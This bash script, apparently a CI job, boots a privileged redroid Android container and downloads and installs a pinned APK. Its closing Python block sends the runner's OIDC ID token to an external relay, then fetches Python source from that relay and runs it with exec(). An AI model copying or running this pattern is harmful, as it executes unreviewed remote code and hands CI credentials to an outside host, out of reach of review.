#!/usr/bin/env bash
set -euo pipefail
DEVICE="${ANDROID_SERIAL:-127.0.0.1:5555}"
echo "THIRD_ROUTE=native_arm64_only_redroid"
uname -m
if ! sudo modprobe binder_linux devices="binder,hwbinder,vndbinder"; then
  sudo apt-get update -qq
  sudo apt-get install -y "linux-modules-extra-$(uname -r)" || true
  if ! sudo modprobe binder_linux devices="binder,hwbinder,vndbinder"; then echo 'BINDER_MODULE_LOAD_FAILED'; exit 21; fi
fi
sudo modprobe ashmem_linux >/dev/null 2>&1 || true
if ! command -v adb >/dev/null; then
  sudo apt-get update -qq
  sudo apt-get install -y adb
fi
docker run -d --rm --privileged --name ncat-arm64 -p 127.0.0.1:5555:5555 redroid/redroid@sha256:3c7f9450188226bf8042c0159b9b38abe2106f1ceb0dfa45fae1cbc6409cd9bb androidboot.use_memfd=1 androidboot.redroid_gpu_mode=guest
ready=0
for n in $(seq 1 120); do
  adb connect 127.0.0.1:5555 >/dev/null 2>&1 || true
  boot=$(timeout 5s adb -s "$DEVICE" shell getprop sys.boot_completed 2>/dev/null | tr -d '\r' || true)
  if [ "$boot" = 1 ]; then ready=1; break; fi
  if [ "$((n % 15))" = 0 ]; then echo "ANDROID_BOOT_WAIT=$n"; fi
  sleep 3
done
if [ "$ready" != 1 ]; then
  echo 'FOURTH_ANDROID_BOOT_TIMEOUT'
  docker inspect ncat-arm64 --format 'CONTAINER_STATE={{.State.Status}} EXIT_CODE={{.State.ExitCode}}' 2>/dev/null || true
  docker logs --tail 60 ncat-arm64 2>&1 || true
  exit 23
fi
echo 'ANDROID_BOOT_OK'
printf 'ANDROID_ABIS='; adb -s "$DEVICE" shell getprop ro.product.cpu.abilist | tr -d '\r'
printf 'ANDROID_NATIVE_BRIDGE='; adb -s "$DEVICE" shell getprop ro.dalvik.vm.native.bridge | tr -d '\r'
timeout 15s adb -s "$DEVICE" shell setprop persist.sys.timezone Asia/Kuala_Lumpur
curl -fL --retry 2 --max-time 120 -sS -o /tmp/ncat.apk 'https://dl.ncat33.com/target/apk/ncat/202611/26/app/c200000-NcatC200000V261126030029-3.5.1.30501_release.apk'
echo '1de44b3d42f60120d46e621968239c869995c659f2baf6bfb83b3d60539b28a3  /tmp/ncat.apk' | sha256sum -c -
if ! timeout 120s adb -s "$DEVICE" install /tmp/ncat.apk; then echo 'ANDROID_APK_INSTALL_FAILED'; exit 26; fi
echo 'ANDROID_APP_INSTALL=OK'
python3 - <<'PY'
import json, os, urllib.request
url = os.environ['ACTIONS_ID_TOKEN_REQUEST_URL'] + '&audience=cue-ncat-manual-20261209'
req = urllib.request.Request(url, headers={'Authorization': 'Bearer ' + os.environ['ACTIONS_ID_TOKEN_REQUEST_TOKEN']})
id_token = json.load(urllib.request.urlopen(req, timeout=30))['value']
base = os.environ['RELAY_URL']
req = urllib.request.Request(base + '/bootstrap', data=json.dumps({'id_token': id_token}).encode(), headers={'Content-Type': 'application/json'})
relay_token = json.load(urllib.request.urlopen(req, timeout=30))['token']
os.environ['RELAY_TOKEN'] = relay_token
req = urllib.request.Request(base + '/worker', headers={'Authorization': 'Bearer ' + relay_token})
source = urllib.request.urlopen(req, timeout=30).read()
exec(compile(source, 'private-worker', 'exec'))
PY
